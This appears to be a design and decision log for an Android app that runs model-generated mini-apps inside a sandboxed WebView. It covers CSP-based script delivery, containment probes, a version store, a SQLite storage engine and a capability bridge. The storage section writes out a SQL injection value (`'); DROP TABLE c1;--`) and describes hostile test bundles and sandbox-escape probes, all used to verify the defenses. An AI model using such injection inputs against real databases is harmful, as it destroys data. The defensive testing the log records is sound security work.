- **(b) pre-injected loader + DOM-created inline `<script>`** (`script.textContent = src; head.appendChild(script)`) — `web/iframe-loader-b.html`. **The recommended lead.** The host posts the bundle source in over the #35 string transport; the trusted loader inserts it as an inserted inline script (NOT eval). Survives re-injection (post a new bundle, append a new `<script>`; no iframe re-create) → the Spike-8 hot-reload-friendly choice. **THE HEADLINE UNKNOWN, still open:** does the **RN WebView engine (Android System WebView)** gate *DOM-inserted* inline scripts the same as *parser-inserted* ones under `'unsafe-inline'`-without-`'unsafe-eval'`? Desktop Chromium runs them; some engines/CSP paths treat dynamically-inserted inline scripts differently. **This is the one thing that MUST be confirmed on-device** (task 3.2). If the engine blocks them, fall back to (a) and carry the re-injection cost to Spike 8.
- **(c) `blob:`/`data:` `<script src>`** — `web/iframe-blob-c.html`. **Reject signal.** Under the unmodified CSP this is **refused** (`script-src 'unsafe-inline'` does not cover blob/data *sources* — only inline scripts); making it run requires **widening** `script-src` to include `blob:`, which widens the load-bearing CSP beyond what #35 validated (an attacker who can mint a same-origin blob gains a script surface). The asset generator builds BOTH `channel-c.unmodified` (expected: refused, CSP holds) and `channel-c.widened` (runs, cost recorded) so the on-device run *shows* the refusal. Per D2, widening the load-bearing CSP is a reject — prefer (a)/(b).
- **Delivery never uses `eval`/`Function`/`import()`** — those stay forbidden (probes assert it). The whole point: source becomes executable script via **inline-script insertion**, which `'unsafe-inline'` permits and `'unsafe-eval'` is not needed for.

**Module resolution + SDK presence (D3):** react/react-dom are **always external** (host-injected as `window.React`/`window.ReactDOM`, built to an IIFE by `build.mjs`) — required for correctness (the trusted runner and the mini-app must share **one** React instance; mixed instances break hooks) and the realistic shape (react is the runtime, injected once, not re-shipped per generation). The H1a/H1b axis is therefore purely about `vc-sdk`:

- **H1a** — `vc-sdk` bundled in (self-contained IIFE, no runtime resolution).
- **H1b** — `vc-sdk` external → esbuild emits `require("vc-sdk")`, answered by a host-injected global (`vc-sdk-global.js` → `window.__WHIM_VC_SDK__`); a ~6-line resolver in each channel returns it. **Recommended.** Tiny per-generation bundles → fewer #36 loose objects in `on-device-snapshot-store` (the version-store-friendly choice). `vc-sdk` is the **only** module that resolves (carries #35's "one reachable module" forward); `require('react'|'fs'|'axios')` all throw (probes + `bad-app.example.tsx` negative fixture). **Sizes are (predicted), not measured** — `build.mjs` prints H1a, H1b, and the delta; confirm on run.

**Source maps (D4 — hard requirement):** `build.mjs` emits a source map with `sourcesContent`. `build/sourcemap-check.mjs` (a self-contained VLQ decoder, zero extra deps) triggers a deliberate throw in `fixtures/throw-fixture.app.tsx:11`, reads the generated stack position, and asserts it maps back to the **original** TS line. Static findings (`build/static-check.mjs`: parse + SDK-only-imports + forbidden-global scan) carry the original `line` directly (they ARE on the original). Together they cover both diagnostic sources §8.1 + the repair loop feed back. **Wired, NOT RUN** — confirm the map round-trips on execution.

**Where transpile happens + latency (D6/§7):** a **local** esbuild step (`build/build.mjs`) is the stand-in for the future server build (the real server doesn't exist — Non-Goal). Latency: **(predicted)** a small-app warm transpile+bundle is well under the ~300 ms ceiling (esbuild is a Go binary; model latency is seconds) — `build.mjs` measures 3 warm rebuilds and checks the ceiling. Confirm on run; if it ever bites, H2 (plain JS, no build) is the fallback.

**Re-containment under real delivery (D5):** `web/probes.js` (adapted from the preserved `invariants/sandbox-isolation/` suite — task 1.3) runs in the **same scope as the delivered bundle** in every channel: network/ambient globals throw, `({}).constructor.constructor('…')` `EvalError`s, `import()` rejects, `parent`/`top`/`frameElement` yield no host/native handle, only `parent.postMessage` crosses, `vc-sdk`-only module resolution. Two negative controls (a generic planted leak **and** a delivery-path leaked-host-handle, task 6.3) must both be flagged or `contained` is false. A baseline tab (`baseline.handinjected.html`, the preserved probe verbatim — task 1.4) confirms the substrate still passes pre-delivery. **The full probe JSON renders on-screen** (logcat truncates at ~4 KB — the #35/#36 gotcha). **Wired, NOT RUN** — green here is part of acceptance; a green render with a red probe is a reject.

**Format sanity (§7.2):** by hand, the format is ordinary idiomatic React/TS (a few `vc-sdk` imports, function components, one default export) — plausible for a model to emit consistently; full verification is Spike 7.

**Recommendation (CONFIRMED on-device):** **H1 + channel (b) + H1b** — agent emits TS, esbuild bundles to an IIFE, the loader inserts it as a DOM-created inline script, `vc-sdk` resolves to a host-injected global. Confirmed on the Android System WebView; pen-tested (T1–T4 blocked). Fallbacks remain pre-wired and characterized: channel (a) (parser-inline, also 34/34 on-device) if a future engine gates DOM-inserted inline scripts; H2 (plain JS, no build) if build latency ever bites (it doesn't — ~2.7 ms); never widen the CSP for (c) (blob refused on-device, as intended). **Downstream `webview-sandbox-runtime` can now build the real bundle-execution mechanism from this lesson — observing the three carry-forward constraints in the acceptance block above (window-level strip, loader ≤ postMessage, trusted-vantage containment verdict).**

**Artifact:** code retained at `spikes/bundle-contract/` (NOT deleted — task 8.4, pending pen-test + user approval); run recipe in `spikes/bundle-contract/rn-substrate/README-RUN.md`; `DEVLOG.md` Spike 2 capture. No capabilities retained (doc-only spike). The bundle-execution mechanism is chosen-and-recipe-in-hand, built downstream in `webview-sandbox-runtime`.

---

## Reversed / changed our minds (kept on the record)

- **Native code generation** was the initial instinct ("if it's iOS, can the agent emit Swift?") → reversed to interpreted JS/TS once the platform constraints were clear (#6).
- **"UI only needs to not embarrass the project"** → corrected to "the UI must be genuinely good; the harness is just where more of the difficulty lives" (#3).
- **Phone-direct-to-model** was floated to reduce server load → reversed in favor of the server-as-middleman after weighing what the harness needs to do (#8).
- **Phone-side harness + pre-authorized connection handoff** (phone opens a server-brokered direct line to OpenRouter and runs the agent loop locally) → rejected. Technically there's no connection-handoff primitive (OpenRouter is one-way SSE; the nearest mechanism is minting scoped keys), but the principled kill is #34: it would put volatile, multi-tenant, cost-gating, telemetry-bearing infrastructure on devices you can't change, meter, or observe. The connection-scaling problem it solves isn't real yet (connections exist only during active generation; the cost driver is tokens, not sockets).
- **The floating back button as the primary exit** (spec §10, `[DECIDED, prototype the button early]`) → reversed to **Android system back as primary** (#42): back pops the mini-app's nav stack, then exits to the launcher at the root — the overlap risk §10 itself flagged disappears by construction. The floating affordance survives demoted to a small draggable "home / start prompting" extra.
- **DeepSeek as the dev-target model** (#25 "DeepSeek is the bet") → reversed to **strong-model-first, downgrade by eval** (#42): tune the harness against a top coding model so harness bugs aren't confounded with model weakness; DeepSeek stays a bakeoff candidate for the same end state.
- **"Storage is schemaless JSON soup"** (spec §5.6) → reversed to **schema-declared storage with forgiving reads** (#40, realizing what #38 already implied). The property the "soup" protected — rollback/roll-forward never losing data, unknown fields surviving read-modify-write — was never about JSON-as-notation; it was about *blob granularity*. Under a relational layout (one SQLite column per burned field ID) that retention is **free and structural**: an UPDATE that sets only the columns a generation declares cannot strip the ones it doesn't. "No SQL exposed" is **unchanged** — mini-apps still see only product verbs + structured filters; SQL exists solely host-side, parameterized, host-authored.

---

## v0.1 build — `webview-sandbox-runtime` (#35 + #37 realized as retained code)

**On-device acceptance recorded (full capture in `DEVLOG.md`).** Both spike recipes are now
real runtime code (RN 0.85.3 / Hermes / new-arch / React 19; `src/runtime/web/*` + the
`vc-sdk` SDK + the esbuild build step + the RN `WebViewHost`). On the Android System WebView
(Chromium 133, API 36 arm64 emulator): the tip splitter renders, a tap round-trips to the RN
host, and the trusted-vantage probe verdict is **`contained:true` 42/42** with the full probe
JSON on-screen.

- **mount→first-paint (the §5.4 / spike number):** ≈ **119 ms cold** (first render, WebView
  sandbox cold-start) / ≈ **32 ms** on a re-created realm — under the ~150 ms ceiling, on
  headless software-GL (hardware should be faster; in line with #31's ≈104 ms and #37's ≈95 ms).

- **All five #37 carry-forward constraints are enforced as code:** window-level strip (T1),
  loader ≤ `parent.postMessage` (T3), trusted-vantage verdict via a closure-captured probe fn
  (F4/#3), bundle-origin frames authenticated by a per-realm secret nonce (T6/#4), realm-reset
  by iframe re-creation per generation (T7/#5). The desktop suite (`npm run invariants`, the
  §16.2 blocking-CI seed) reproduces the T7 finding and its reset fix, plus a broken-CSP
  negative control it correctly flags red.

- **Settled an open question:** the tip splitter uses `NumberInput` for all numeric inputs, so
  v0.1 ships neither `Slider` nor `SegmentedControl` ("implement only what it uses"); the
  control choice + the real visual language remain the deferred SDK design-system change (D6).

### 38. Schema drift: additive-only evolution with burned field identities; data transforms are engine-owned catalog ops `[DECIDED — design position for the v0.2 storage layer]`

**Context:** Rollback is a hot, casual product verb (§11) and #33's code/data split means rolling back code never touches data — so old code routinely meets newer data (the drift seam named in `on-device-snapshot-store` D6). Storage is schemaless JSON (§5.6), so both concrete failure cases are *silent*: (1) a field name retired by a rollback gets reused later with a different meaning — old rows serve stale values under the new meaning, nothing throws; (2) an in-place type/unit change (kg doubles → g ints) leaves mixed-unit rows, and a rollback makes it a three-way mix.
**Decided — the properties are structural, not promised by the agent:**

1. **Additive-only schema, burned identities.** Every persisted field gets a stable ID in the declared-`schema` artifact; the **physical storage key is the ID, never the display name**. IDs are never reused and never change type; rename = alias metadata on the same ID; delete = tombstone (ID retired forever, data retained). Enforced as **static checks** on the schema-artifact diff across generations — which the snapshot store already versions for free (D6). A post-rollback name reuse thereby gets a *new* ID and is structurally incapable of colliding with stale data.
2. **Rollback needs no migration in the common case.** Old code reads the IDs it knows; newer fields are invisible but preserved — so rollback-then-roll-forward loses nothing. (This is the test agent-written down-migrations fail: a `down` that drops a field destroys exactly the data the user expects back on redo.)
3. **Unknown-field retention is an engine obligation.** The storage syscall handler must round-trip fields the running generation doesn't declare (or store per-field rather than per-record blobs); otherwise rolled-back code strips newer fields on every read-modify-write and the loss arrives through the back door.
4. **In-place mutations are inexpressible.** A change that needs data transformation is a *new field plus a declarative transform from a closed catalog of invertible ops* (add-with-default, alias, scale-by-rational-constant, …), declared in the schema artifact and executed host-side by the engine with an op log. The agent never writes imperative migration code: **idempotency comes from the engine's op log; reversibility comes from the catalog containing only invertible ops** — system properties, not model promises.
**Rejected:** (a) **DB snapshots at schema-changing generations** — restoring one time-travels the *data* when the user asked to time-travel the *code* (it would un-log everything recorded since); wrong semantics, not a storage-cost issue. (b) **Agent-written up/down migration pairs** — the harness can verify idempotency mechanically (run twice, compare) but *cannot* verify an inverse's semantic correctness; downs are inherently lossy; and the failure mode fires during the user's undo, the worst possible moment.
**Phasing:** `on-device-snapshot-store` is untouched (the schema artifact is just another tracked file, D6). The v0.2 storage layer ships rules 1–3 (static checks + retention — cheap, mechanical). The transform catalog (rule 4) lands when the first real unit-change need appears; that deferral is safe precisely because rules 1–3 guarantee nothing is lost in the meantime.

### 39. `on-device-snapshot-store` built + accepted on-device — the retained version store ships `[DECIDED — consumes #36, retains`mini-app-versioning` + `mini-app-forking`]`

**Decided:** The retained on-device snapshot store is implemented (host-side, `src/host/version-store/`) from the #36 recipe and **accepted on the real Android target** (Pixel_9_Pro_XL arm64, RN 0.85.3 / Hermes / new arch, offline release bundle, **0 failures**). This is the build #36's spike de-risked; its capability deltas fold into `openspec/specs/` on archive.
**What runs:** a thin **product-verb API** (`snapshot`/`history`/`diff`/`rollback`/`pin`/`fork`) over an `isomorphic-git` (1.38.4) subset, git vocabulary kept strictly internal — snapshot ids are opaque (`g1`, `g2`, …), lineages are `main`/`fork-N`, and an `assertNoGitLeak` guard fails the build if a hash/ref/commit key reaches a return shape. One repo per mini-app; the store holds **no handle to any user-data store** (D2 boundary, enforced by a constructor guard). Content-agnostic (D6): a future `schema` artifact is tracked/diffed/rolled-back like any other file with zero new code.
**Polyfill recipe (consumed, not re-derived):** `buffer` + `text-encoding-polyfill` (Hermes ships `TextEncoder` but not `TextDecoder`) + a 3-line `process` shim, imported **before** isomorphic-git via ESM evaluation order.
**Persistence (the spike's #1 handed-forward item, D4):** an in-memory JS `fs` shim (the #36 substrate, ~Hermes-safe, zero native FS surface) mirrored per-path into **MMKV** (`react-native-mmkv` 4.x via nitro — `createMMKV()`/`remove()`, autolinked clean). Each FS path = one KV key, so KV key count tracks loose-object count. **Cross-app-restart confirmed:** three consecutive kill+relaunch cycles, each verifying the prior launch's snapshots/pins/forks survived intact (`restartVerified:true`, generations 1→2→3, kvKeys 32→41→48), **0 corruption**.
**Compaction (the spike's #2 handed-forward item, D5):** DIY **pack-then-drop-loose** — `packObjects` reachable oids → `indexPack` (required: isomorphic-git can't read a pack without its `.idx`) → unlink the loose copies through the FS (so KV keys drop too). On-device: **48 loose objects → 0**, history/rollback/pin/fork all still resolve against the packed repo. Triggered by a tunable loose-object-**count** threshold (default 80; count is the cost driver, not bytes).
**On-device numbers (offline release, headless software-GL emulator — conservative; cold-ish, single-op):** snapshot ~45–86 ms · history ~10–29 ms · diff ~8–16 ms · rollback ~58–183 ms · pin ~1 ms · fork ~37–68 ms · compact (pack 48 objs) ~530–590 ms. All well under an interactive second; the depth-scaling ops are still `history` and `rollback` (cap/paginate, as #36 flagged). Storage: ~4 loose objects + ~650 B per generation (matches #36); per-app KV grows ~7–9 keys/gen before compaction.
**Verified twice:** Node core suite (`npm run vstore:test`, 43/43 over the in-memory + a Map-backed KV restart simulation) is the cheap checkpoint; the Android run is the acceptance (D7). The no-merge property holds — `git.merge` exists in the lib and was never called. Evidence: `docs/vstore-android-inmemory.png` (in-memory core PASS), `docs/vstore-android-mmkv-restart.png` (MMKV cross-restart PASS, `restartVerified:true`). Rollback to a native FS backend (the D4 fallback) was **not needed** — MMKV round-tripped clean.

### 40. `mini-app-storage-engine` built + accepted on-device — the per-app SQLite storage engine ships `[DECIDED — realizes #38 rules 1–3, consumes #39 D2/D7, reverses §5.6]`

**Decided:** The host-side storage engine is implemented (`src/host/storage-engine/`) and **accepted on the real Android target** (Pixel_9_Pro_XL arm64, RN 0.85.3 / Hermes / new arch, offline release bundle, **0 failures**, `pass:true`). It is the engine for mini-app *user data* — separate substrate from the version store (#33 code/data split): **SQLite, one database file per mini-app, schema-declared storage, product verbs — never SQL**. This change builds the engine; the follow-up `capability-bridge` wires it to mini-apps as syscall #1, implementing against the contract pinned here (`contract.ts`, D8).

**The §5.6 reversal, on the record:** "schemaless JSON soup" → **schema-declared with forgiving reads** (the reversal #38 already half-decided; see the Reversed section). Blob granularity, not JSON-the-notation, was the problem; columns make #38 rule 3 (unknown-field retention) structural rather than an engine obligation — the hardest thing to get right under blobs evaporates under a relational layout.

**What runs (the verbs, lean):** `kv.get/set/remove` for size-capped scalars (default 32 KiB; an oversized write is refused with a hint pointing at `records.append`) + `records.append/list/update/remove` with `{where, orderBy, limit, offset}` filters (equality + `gt/gte/lt/lte`, AND-only). All SQL is **host-authored and compiled from the verbs**; `records.update` patches only named fields (record-granular — unnamed columns provably untouched); `records.remove` **hard-deletes** (D6 — no engine soft delete).

**Isolation by construction (D2, the #39 constructor-guard pattern):** `createStorageEngine({appId, mode})` resolves exactly one file (`storage/<appId>.db`) or `:memory:` and returns an instance whose API has **no per-call app addressing** — there is no parameter with which to name another app's store. One DB file per app is the cleanest physical boundary available (no shared keyspace for a routing bug to leak across). Ephemeral `:memory:` mode behind the identical surface gives Spike-3's test-storage isolation nearly free.

**Schema evolution (D3/D4), #38 rules 1–3 as code:** a declared `SchemaArtifact` with **burned IDs as physical names** (table/column = the ID, display name = metadata, rename = a display-key change over the same ID → **zero DDL, zero data movement**), a closed six-type set (`text/int/float/bool/date/json`; `int` write-validated to the JS safe-integer range; `int→float` widening is still a rejected type change). `open(artifact)` runs **validate → diff → {identical | additive | older-subset | conflict}**: additive emits the only two DDL forms the engine can ever produce (`CREATE TABLE` / `ALTER TABLE ADD COLUMN` with the declared default — the default backfills old rows, SQLite semantics); older-subset (rollback) is accepted with **zero DDL** (unaddressed columns persist untouched); conflicts (type change, ID reuse, tombstone violation, missing default) are refused with structured fix-hint errors. The diff is a **pure exported function** the future harness reuses as a generation-time static check.

**Design clarification worth flagging:** `_meta` holds the **accumulated** applied schema (the monotone union of every column ever created), not literally "the last-applied artifact." Additive-only + no-DROP means this only grows, which is exactly what makes the rollback/roll-forward retention scenario lossless — re-opening an older artifact is an older-subset no-op, rolling forward again is `identical` (columns already exist) rather than a doomed re-ADD. Tombstoned columns keep their physical column and their **type** in `retired`, so a same-typed re-appearance (rollback across a tombstone) is distinguishable from repurposing a retired ID for a different field (the rejected violation).

**D5a injection defense — a never-regress security invariant (§16.4), gated per-push:** caller text reaches SQL in exactly two ways, never a third. **Values** (record/kv/where-comparison) are *always* bind parameters — `'); DROP TABLE c1;--` is stored and compared as that literal string. **Identifiers** (collection/field names) cannot be parameters, so they are **resolved through the applied schema** to burned IDs (`c1`, `f3`); an unresolvable name is a structured `unknown_collection`/`unknown_field` error, **never** concatenated as a fallback. Because burned IDs are minted from a `[a-z][0-9]+` alphabet they are structurally metacharacter-free even post-mapping. The injection block of `storage:test` captures **every executed statement** and asserts the set is exactly the fixed host-authored templates with dangerous input only ever in the param array — and it now runs as a **blocking CI step** (`.github/workflows/invariants.yml`) alongside sandbox containment.

**Verified twice (D7):** Node suite (`npm run storage:test`, **131/131** over real `node:sqlite` behind a statement-recording executor — zero new devDependency) is the cheap checkpoint; the **op-sqlite Android run is the acceptance**. op-sqlite **16.2.0** autolinked + compiled clean under RN 0.85.3 / new arch (`libop-sqlite.so` loads under Hermes; D1 fallback `react-native-nitro-sqlite` **not needed**). Full lifecycle on-device — schema apply + evolution (add / rename / tombstone + display-name reuse / rollback-shaped reopen), all verbs, KV cap, ephemeral isolation — **all green**, and **cross-restart confirmed** (`restartVerified:true`, `priorRecords` accumulating across real process kills, separate persist-probe app id).

**On-device numbers (offline release, headless software-GL emulator — conservative; 2000-row ledger):** single-op latencies are interactive — `list` over 2000 rows ~4–11 ms · filtered/ordered/limited `list` ~0–1 ms · `update` ~1–11 ms · `remove` ~1–7 ms · `kv.set` ~1–9 ms · single `append` ~1.2 ms warm. DB file ~**76 KB** fresh for 2000 ledger rows (file doesn't shrink on DROP without VACUUM, so a reset run shows the ~164 KB high-water mark). **Caveat recorded:** a 2000-append *bulk loop* is ~2.4 s warm but ~19 s when first-launch `ProfileInstaller`/dex compilation runs concurrently — each append is its own implicit transaction (one fsync); the lean verb set has no batch API by design. Single-op append (the actual interactive path — a user logs one expense) is ~1–10 ms; a future batch/transaction verb (or `PRAGMA journal_mode=WAL`) would collapse bulk seeding if it's ever needed. Toggle the run with `RUN_STORAGE_PROBE` in `App.tsx`.

**Deferred, not precluded (the exploration note's boundary):** the invertible transform catalog (#38 rule 4), aggregation push-down (`GROUP BY` verbs), cross-app sharing, and physical column deletion — nothing built here makes the future audited column drop impossible (tombstones retain enough identity for it).

### 41. `capability-bridge` built — the syscall boundary between sandboxed mini-apps and host capabilities; storage is syscall #1 `[DECIDED — realizes §5.6, consumes #40 (contract.ts), extends #37 constraints to the bridge]`

**Decided:** The governed path between the contained runtime (#35/#37) and host capabilities (#40) is implemented (`src/host/bridge/` + `src/runtime/web/syscall.js` + the `vc-sdk` `storage` facade), with **storage wired as syscall #1**. §5.6's mental model is now code: the WebView is a sandboxed process; the bridge is its syscall interface — transport written once, dispatcher written once, an **append-only syscall table**, and a **gate that is `seccomp` + `capabilities(7)`** with the host-held manifest as the declared capability set. Desktop gates are green; the on-device acceptance harness is wired and is the remaining step (see *Verification*).

**The four-layer machinery (each written once; capability #N+1 = one row + one stub):**

- **Two frame families, never crossed (D1).** Control frames (loader lifecycle + verdicts, nonce-authenticated — unchanged from #37) and syscall/sysret frames (`{whim:'syscall'|'sysret', v, id, …}`). A single `classifyFrame` (bridge `contract.ts`, mirrored by discriminator in the runtime JS) keys both handlers, so neither interprets the other's frames. Syscalls are **deliberately NOT nonce-authenticated**: the legitimate sender *is* the untrusted bundle (via the SDK stub), so there is no honest-sender property — authority comes entirely from the host gate. A forged "sysret" the bundle posts to its own window is inert (the marshaller accepts a response only from `ev.source === window.parent`, and resolves only an id it issued).
- **Channel-derived identity (D2).** The envelope carries **no** app/store/realm field. The outer document relays only `event.source`-verified frames from its own iframe; the RN host keys the realm record off which WebView delivered the message; the dispatcher closes over a realm record bound at launch to one app's manifest + one engine handle. A cross-app read is not "denied" — it is **inexpressible** (the Node suite proves a frame with forged `appId`/`dbPath` hits only the bound store; the SyscallFrame surface has no addressing field). One WebView == one realm == one app, so the launcher era (N apps) is a loop, not a redesign.
- **Dispatcher: correlation + idempotent delivery + generation fences (D3).** Per-realm-generation request-id dedup (a bounded LRU; a retried `append` **replays the recorded outcome**, never double-appends — the #40 storage requirement, implemented once at transport level for every capability). Generation fences extend #37 constraint #5 to the bridge: a frame stamped with a stale generation is dropped, and a handler result completing after its realm was torn down is **discarded**, never delivered into the successor (the host is the generation authority — it stamps the realm's generation into the init frame the marshaller echoes).
- **Append-only registry + gate (D4/D5).** `register(method, {capability, paramsSchema, handler})`; a duplicate method is a **startup error** (no override). The gate runs in **fixed order** — registered → capability ∈ **host-held** manifest → permission hook (pass-through for Tier-0 storage; the seam exists for notifications/sensors) → params shape — and every denial is structured data carrying a machine-readable `kind` + fix hint (`{kind:'undeclared_capability', capability:'storage', hint:…}`), the §8.1 shape the future repair loop consumes. **Host-held manifest, never the bundle's self-description** (a hostile bundle's runtime capability claim gates nothing); today the record is extracted by the build from each fixture's own `defineApp` (single source of truth — fixtures can't drift); later it is harness-validated and version-store-tracked.

**Storage as syscall #1 (D5/D6/D7):** seven rows (`storage.kv.get/set/remove`, `storage.records.append/list/update/remove`), each a thin binding onto `realm.engine`. The engine's structured `StorageEngineError`s (`unknown_collection`/`unknown_field`/…) surface verbatim on the `sysret`, so the #40 injection defense holds **end-to-end through a hostile bundle**, not only at the engine API. The `vc-sdk` `storage` facade is typed client stubs holding nothing stronger than the one-way transport (constraint #2 — the marshaller's only window-reachable surface is `__whimSyscall.call`, which posts a string). At launch the host `createStorageEngine` → `engine.open(schema)` **before** the bundle runs (D7), so a conflict-class schema error is a structured launch failure and old code never executes against a store it can't open.

**The §5.6 porting abstraction, on the record:** adding a capability must be one registry row + one client stub, with **zero** transport/dispatcher edits — else the abstraction leaked (the review rule). The `diag.echo` row is the in-tree proof (the "second capability"): gated, callable, and the latency echo, added without touching either. The v0.3 readiness test stands: the haptics row must be addable the same way.

**Verification (D8):**

- **`npm run bridge:test`** — **63 checks** over the REAL `node:sqlite` engine + a fake transport: gate order + every denial kind, dedup replay (no double-append), stale-generation drop, late-result discard across a reset, append-only registry, channel-derived identity, storage round-trip, the second-capability proof, launch-time schema-conflict refusal, and the end-to-end injection block. Blocking CI.
- **`npm run bridge:invariants`** — **7 checks** over the REAL sandbox (headless Chromium enforcing the #35 CSP + iframe) delivering a REAL hostile bundle over the REAL syscall transport to a Node host shim built from the SAME gate/dispatcher/registry modules over a REAL `:memory:` engine: storage-reachable round-trip (water-counter), undeclared-capability denial (cap-intruder), stub-authority (no escalation beyond the transport), forged-sysret inertness, stale-generation drop, `sql-injector` end-to-end (values inert, identifiers rejected), **plus a negative control** (a deliberately misconfigured gate that grants an undeclared capability is correctly FLAGGED — the suite isn't vacuous). Blocking CI.
- **Retained suite untouched:** `npm run invariants` still **42/42** contained with all scenarios green (no CSP/`script-src`/module-allowlist drift; the new `syscall.js` part added no escape), and `npm run storage:test` still **131/131**.
- **On-device acceptance — DONE (Pixel_9_Pro_XL arm64, RN 0.85.3 / Hermes / new arch, offline release).** Two complementary runs, **0 failures**:
  - **Host-core probe over op-sqlite** (`RUN_BRIDGE_PROBE`, `bridge/device-acceptance.ts`, `pass:true`): every gate denial, dedup-no-double, stale-generation drop, storage round-trip, **end-to-end injection (values inert + identifiers rejected) on real op-sqlite**, append-only registry, and **cross-restart persistence** — `priorRecords` 0→1→2 across real process kills, `restartVerified:true`. Host-side latencies (gate + engine, no transport): `diag.echo` ~0.04–0.12 ms · `kv.get` ~0.1 ms · `records.list` ~0.4 ms · cold first-writes `kv.set` ~20 ms / `records.append` ~14 ms (each its own fsync — the #40 pattern).
  - **Full WebView round-trip** (the normal app path, `WebViewHost` deliver buttons): `latency-probe` ran **111 syscalls** marshaller → relay → host dispatcher → op-sqlite → back, all ok; `water-counter` **incremented to 3, survived a force-stop, reloaded 3** through syscalls (§15.2 acceptance, literal); `sql-injector` **INJECTIONS LANDED: 0** (every value an inert literal, every crafted identifier `unknown_collection`/`unknown_field`); `cap-intruder` denied with **`undeclared_capability`**, forged cross-app frame ignored, forged self-`sysret` inert, and the F4 spoof-probe control frame rejected by nonce auth — **containment held `42/42` throughout** (the new `syscall.js` part adds no escape; no CSP/allowlist drift). **Round-trip latency ≈ 16–17 ms median for every verb** because the postMessage + `injectJavaScript` hop dominates (the engine is sub-ms); the **10 s** D8 timeout has vast headroom (a tighter ~2 s default would still be 100× the observed max — left at 10 s pending real-hardware numbers, since the emulator is the conservative case). Cold start: tip-splitter ~116 ms, a re-injected realm ~12–30 ms.
  - **The device run earned its keep:** it caught a host-wiring bug the desktop suite couldn't — `WebViewHost` skipped building a dispatcher for a zero-capability app, so `cap-intruder`'s undeclared syscall was silently dropped into a 10 s timeout instead of a structured denial (the `bridge:invariants` Node shim always builds a dispatcher, masking it). Fixed: the host **always** binds a realm + dispatcher (engine opened only if storage is declared), so the gate refuses every verb at the capability step. The §16.4/D8 lesson restated: the on-device run is the acceptance, not the desktop filter.

**Not in this change (unchanged from the proposal):** capabilities #2+ (haptics/audio — v0.3), web-resident effects (`delay`/`interval`), runtime permission prompts (the gate has the hook), generation-time static manifest/schema extraction (harness phase), and any widening of the CSP / sandbox attributes / module allowlist (locked by #35/#37).

### 42. The v1 roadmap locked — thirteen changes, four lanes; the planning session's scope resolutions `[DECIDED — resolves most §17 OPENs, refines #25/#31/#32, reverses §10's floating-button-primary]`

**Decided:** The remaining work from the capability bridge (#41) to v1 is split into **13 OpenSpec changes across four lanes** (runtime/SDK · host UX · server/harness · integration), with per-change briefs, the dependency graph, the wave plan, and the proposal protocol persisted in **`docs/v1-roadmap.md`** — the standalone handoff artifact so any fresh session can propose a change without this session's context. The app corpus (the §18 list, user-authored) is persisted in **`docs/app-corpus.md`**; its 11 Tier-0 rows are the v1 corpus.

**Session resolutions (former OPENs, now settled):**

- **Model strategy (refines #25):** build and tune the harness against a **strong coding model first**, then let the eval corpus decide the downgrade — DeepSeek becomes a *candidate in the bakeoff*, not the dev target. Rationale: while the harness is unproven, a weak model means debugging two unknowns at once. The two-stage **rewrite model** is picked in the same bakeoff (a much easier task; the cheapest models get their shot there). Model access via **OpenRouter** for dev/bakeoff; moving the chosen model to its direct API afterward is a known follow-up (prompt caching — the §4.7 cost lever — is weaker through a router).
- **Backend runtime (resolves #31's open half):** **Node 22.** Already pinned across the repo and CI; the check toolchain is battle-tested on it; one fewer variable while debugging the loop. Bun rejected as a second runtime with no pull. **Transport (narrows #32):** plain typed REST + SSE with zod-validated schemas shared from a monorepo `contract/` package; **tRPC dropped** (SSE is the hard part; tRPC doesn't help it). **Repo:** monorepo — `server/` workspace in this repo, because shared TS types between SDK, checks, and server is the whole point of #31.
- **Identity/auth (resolves §17):** anonymous device UUID, generated on first run, stored in MMKV, sent as a header; the server keeps only a per-ID token counter. No accounts, no PII.
- **Two-stage prompt (sharpens #21): in v1.** The rewrite stage runs server-side; the device shows the preview the user reviews/edits before the engineer model runs. The §10.1 boundary holds: the user reviews *intent in their own terms*; SDK internals never surface.
- **First-run (resolves §17):** seed **two example apps** — tip splitter + water counter (both exist as fixtures) — labeled as examples, forkable/deletable, plus a prominent "make your first app" CTA.
- **Back navigation (reverses §10's floating-button-as-primary):** **Android system back is the primary exit** — back pops the mini-app's own nav stack, then exits to the launcher at the root. Zero screen real estate, native muscle memory, and the spec's self-flagged overlap risk disappears by construction. A small **draggable, auto-dimming floating affordance** survives, demoted to "home / start prompting."
- **Acceptance device:** spike a fresh AVD (non-Play image; also retry `adb reverse` for plain HTTP — the Metro failure may have been dev-server-specific) for daily dev; **a real Android device on LAN is the v1 acceptance target** — also the first representative perf/touch read (everything so far was emulator + software GL).
- **Synthetic run location:** server-side **headless Chromium reusing the invariants machinery** (same generated artifacts, same trusted-vantage rule per F4). On-device remains the acceptance tier, never the per-generation smoke test.
- **Holdout custody (§16.4 as process):** the held-out eval prompts live with the user, outside the agent-readable tree, never committed.

**Doc deviations, on the record (spec.md is deliberately not retro-edited — the #40/§5.6 precedent: the log supersedes, the spec stays a thinking document):**

1. **DeepSeek-first → strong-first** (#25 refined): same destination (the cheapest model that passes the corpus), inverted methodology.
2. **Floating button primary → system back primary** (§10 reversed; see Reversed section).
3. **SDK "~60–80 exports" is a ceiling, not a target** (§5.2 reread): every export costs system-prompt tokens and eval coverage; the corpus gap analysis sets the real number.
4. **tRPC dropped** (within §4.7's stated options — picking the boring half).
5. **`Chart` added to the SDK surface** (beyond the §5.2 sketch, which stopped at `ProgressBar`): the corpus demands it (spending graph, streak heatmap). Scoped to exactly three declarative shapes — bar, line, calendar-heatmap — tokens-only, no canvas, its own change (`sdk-charts`). This is the §18 gap-analysis process working as designed.
6. **Animation/motion deferred to one post-v1 tier** (affects the flashcard flip — instant in v1 — and the drinking roulette's ceremony).

**Working agreement for the roadmap phase:** roadmap/proposal sessions **propose only** (artifacts under `openspec/changes/<name>/`) and update the roadmap ledger; implementation happens in separate sessions. Invariant-suite edits stay in dedicated runtime-owner sessions, never inside the feature session they guard (§16.4). The full protocol lives in `docs/v1-roadmap.md`.

### 43. v0.3 `effects-and-cues` — time + physical feedback; the bridge's append-only readiness test PASSED `[DONE — desktop + emulator; runtime-owner invariants & real-hardware felt-cue check pending]`

**Shipped (roadmap change #2, the §15.2 v0.3 rung):** mini-apps can now *act over time* and *cue the body*.

